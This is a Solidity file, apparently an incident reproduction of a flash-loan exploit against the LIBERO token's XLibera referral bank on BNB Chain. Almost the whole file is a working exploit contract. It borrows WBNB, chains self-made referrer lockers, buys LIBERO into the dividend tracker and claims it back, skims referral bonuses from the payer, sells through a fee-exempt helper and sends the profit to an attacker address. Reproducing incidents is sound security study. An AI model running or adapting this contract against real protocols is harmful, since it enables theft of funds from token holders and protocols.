// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-21 LIBERO incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: a PancakeSwap V3 flash loan
// supplies the WBNB working capital, so the contract starts empty and the WBNB
// left after the loan is repaid is the profit.
//
// XLibera's bank pays a referral bonus of 10% of any dividend a holder claims,
// out of the payer 0x87e4...'s own LIBERO balance, with no check that the claimed
// dividend came from the protocol and no lock-up between lock, claim and bonus.
// The attacker buys LIBERO straight into the dividend tracker, claims it all back
// through a self-staked lock, and then has five self-made lockers - chained as each
// other's referrers above the staker - call claimReferralBonus(), skimming 73.5M
// LIBERO from the payer. Everything is sold through an existing fee-exempt helper.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256, uint256, uint256);
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface ILiberoLock {
    function createLock(uint256 amount, uint256 lockDays, address referrer) external;
}

interface ILiberoBank {
    function claimReferralBonus() external;
}

IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant SOL = IERC20(0x570A5D26f7765Ecb712C0924E4De545B89fD43dF);
IERC20 constant KOL = IERC20(0x5569eDD2e1535Be2003470b2663F2Ff77e83d27e);
IERC20 constant LIBERO = IERC20(0x0DFCb45EAE071B3b846E220560Bbcdd958414d78);
IERC20 constant KOL_SOL_LP = IERC20(0x0717BeA0F5F52912a78dC114e5EE89B32170670c);
ILiberoLock constant LOCK = ILiberoLock(0x2a873F66084FbE4f284771F199FCA94fbea0054e);
ILiberoBank constant BANK = ILiberoBank(0xC6631cf07DCEA65C51E54bb7bcdacFeea0E10174); // XLibera_v2 Bank
address constant SELLER = 0x1F614De067F553C87A459567B3a9B54679Fa0024; // fee-exempt in LIBERO

// One locker. The attack uses six: five referrers and the account that holds the power.
contract LIBEROLocker {
    address immutable owner = msg.sender;

    function lock(uint256 amount, address referrer) external {
        require(msg.sender == owner, "owner");
        KOL_SOL_LP.approve(address(LOCK), amount);
        LOCK.createLock(amount, 1460, referrer);
    }

    function claimDividends() external {
        require(msg.sender == owner, "owner");
        (bool ok,) = address(BANK).call(abi.encodeWithSelector(0x60c43e2f));
        require(ok, "claim failed");
        LIBERO.transfer(SELLER, LIBERO.balanceOf(address(this)));
    }

    function claimBonus() external {
        require(msg.sender == owner, "owner");
        BANK.claimReferralBonus();
        LIBERO.transfer(SELLER, LIBERO.balanceOf(address(this)));
    }
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IPancakeV3Pool constant FLASH_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849); // token1 = WBNB
    IRouter constant PANCAKE = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IRouter constant BABY = IRouter(0x325E343f1dE602396E256B67eFd1F61C3A6B38Bd);
    address constant DIVIDEND_TRACKER = 0x1C859524c5Fea8c19739780dDEc2E507F8985f08; // LIBERO dividends of the bank

    uint256 constant LOAN = 373_722_905_229_642_969_590;
    uint256 constant LP_SEED = 0.33 ether;
    uint256 constant UNSPENT = 2 ether + 1;
    uint256 constant REFERRER_LOCK = 14;

    function run() external payable {
        WBNB.approve(address(PANCAKE), type(uint256).max);
        WBNB.approve(address(BABY), type(uint256).max);
        SOL.approve(address(PANCAKE), type(uint256).max);
        SOL.approve(address(BABY), type(uint256).max);
        KOL.approve(address(PANCAKE), type(uint256).max);
        FLASH_POOL.flash(address(this), 0, LOAN, "");
        uint256 profit = WBNB.balanceOf(address(this));
        WBNB.transfer(ATTACKER, profit);
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        require(msg.sender == address(FLASH_POOL), "not the pool");

        // 1. 0.33 WBNB -> SOL, half of the SOL -> KOL, both into the KOL/SOL pair.
        swap(BABY, WBNB, SOL, LP_SEED, address(this));
        swap(PANCAKE, SOL, KOL, SOL.balanceOf(address(this)) / 2, address(this));
        PANCAKE.addLiquidity(
            address(KOL),
            address(SOL),
            KOL.balanceOf(address(this)),
            SOL.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );

        // 2. Five referrers, each the referrer of the one before it; the staker sits below the first.
        LIBEROLocker[5] memory referrers;
        for (uint256 i = 0; i < 5; i++) {
            referrers[i] = new LIBEROLocker();
        }
        for (uint256 i = 0; i < 5; i++) {
            KOL_SOL_LP.transfer(address(referrers[i]), REFERRER_LOCK);
            referrers[i].lock(REFERRER_LOCK, i < 4 ? address(referrers[i + 1]) : address(0));
        }
        LIBEROLocker staker = new LIBEROLocker();
        uint256 lp = KOL_SOL_LP.balanceOf(address(this));
        KOL_SOL_LP.transfer(address(staker), lp);
        staker.lock(lp, address(referrers[0]));

        // 3. Buy LIBERO straight into the dividend tracker and claim it back; the referrers claim their bonus.
        swap(PANCAKE, WBNB, LIBERO, WBNB.balanceOf(address(this)) - UNSPENT, DIVIDEND_TRACKER);
        staker.claimDividends();
        for (uint256 i = 0; i < 5; i++) {
            referrers[i].claimBonus(); // @> 10% referral bonus paid from the payer on self-funded dividends
        }

        // 4. The fee-exempt seller turns the LIBERO it now holds into WBNB for this contract.
        (bool ok,) =
            SELLER.call(abi.encodeWithSelector(0x3841ee79, address(LIBERO), LIBERO.balanceOf(SELLER), address(this)));
        require(ok, "sale failed");
        swap(BABY, SOL, WBNB, SOL.balanceOf(address(this)), address(this));

        require(WBNB.balanceOf(address(this)) >= LOAN + fee1, "cannot repay");
        WBNB.transfer(address(FLASH_POOL), LOAN + fee1);
    }

    function swap(IRouter router, IERC20 from, IERC20 to, uint256 amount, address recipient) internal {
        address[] memory path = new address[](2);
        path[0] = address(from);
        path[1] = address(to);
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, recipient, block.timestamp);
    }
}
